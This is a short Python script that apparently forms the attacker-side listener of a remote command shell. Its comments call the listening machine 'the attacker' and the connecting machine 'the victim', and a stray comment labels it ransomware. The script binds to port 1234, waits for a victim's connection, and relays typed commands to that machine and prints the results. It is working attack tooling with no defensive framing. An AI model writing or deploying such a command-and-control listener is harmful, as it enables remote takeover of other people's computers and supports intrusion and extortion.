import socket

# Server acts as the attacker
with socket.socket() as soc:
    # Listen on all network interfaces (attacker's machine)
    soc.bind(("0.0.0.0", 1234))
    soc.listen()
    print("Waiting for a connection...")
    client, address = soc.accept()  # Wait for connection from the victim
    print(f"Connection established with {address}")
    #ransomware

    command = ""
    while command.lower() != "q":
        command = input("Enter Command>>> ")  # Attacker enters command
        if not command.strip():
            continue 
        client.send(command.encode())  # Send command to victim
        
        # Receive response from the client
        output = client.recv(4096).decode() 
        print(output)
